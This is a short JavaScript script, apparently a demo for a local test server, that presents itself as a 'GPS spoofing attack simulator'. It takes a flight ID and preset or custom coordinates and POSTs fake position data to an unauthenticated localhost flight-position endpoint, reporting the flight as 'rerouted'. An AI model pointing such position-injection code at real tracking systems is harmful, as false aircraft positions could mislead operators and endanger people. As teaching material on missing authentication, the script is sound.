import * as readline from 'readline/promises';
import { stdin as input, stdout as output } from 'process';

const rl = readline.createInterface({ input, output });

const presets = [
  { name: "Null Island (0, 0)", lat: 0, lng: 0, altitude: 1000, speed: 100, heading: 0 },
  { name: "Bermuda Triangle", lat: 25.0, lng: -71.0, altitude: 0, speed: 0, heading: 180 },
  { name: "Area 51", lat: 37.23, lng: -115.81, altitude: 99999, speed: 9999, heading: 90 },
  { name: "North Pole", lat: 90.0, lng: 0.0, altitude: 35000, speed: 800, heading: 0 }
];

async function runSpoof() {
  console.log("\n=============================================");
  console.log("   🚨 GPS SPOOFING ATTACK SIMULATOR 🚨");
  console.log("=============================================\n");

  const idAnswer = await rl.question("Enter Flight ID to target (default: 1): ");
  const flightId = idAnswer.trim() || "1";

  console.log("\nSelect Spoof Destination:");
  presets.forEach((p, i) => console.log(`  ${i + 1}. ${p.name} (Lat: ${p.lat}, Lng: ${p.lng})`));
  console.log(`  ${presets.length + 1}. Custom Coordinates`);

  const choiceAnswer = await rl.question(`\nChoice (1-${presets.length + 1}): `);
  const choice = parseInt(choiceAnswer.trim()) || 1;

  let payload;

  if (choice > 0 && choice <= presets.length) {
    payload = presets[choice - 1];
  } else {
    const latAns = await rl.question("Enter Latitude: ");
    const lngAns = await rl.question("Enter Longitude: ");
    const altAns = await rl.question("Enter Altitude (ft) (default: 30000): ");
    payload = {
      name: "Custom",
      lat: parseFloat(latAns) || 0,
      lng: parseFloat(lngAns) || 0,
      altitude: parseFloat(altAns) || 30000,
      speed: 500,
      heading: 0
    };
  }

  console.log(`\n[!] INITIATING SPOOF ATTACK ON FLIGHT ${flightId}...`);
  console.log(`[!] INJECTING FAKE COORDINATES: ${payload.lat}, ${payload.lng} (${payload.name})`);

  try {
    const res = await fetch(`http://localhost:8080/flights/${flightId}/position`, {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      body: JSON.stringify({
        lat: payload.lat,
        lng: payload.lng,
        altitude: payload.altitude,
        speed: payload.speed,
        heading: payload.heading
      })
    });

    if (res.ok) {
      console.log("\n[+] ATTACK SUCCESSFUL! Target flight rerouted.");
      console.log("Response from server:");
      console.log(await res.json());
    } else {
      console.log(`\n[-] ATTACK FAILED. Server responded with status: ${res.status}`);
      console.log(await res.text());
    }
  } catch (error) {
    console.error("\n[-] ERROR: Could not connect to server.", error);
  } finally {
    rl.close();
  }
}

runSpoof();
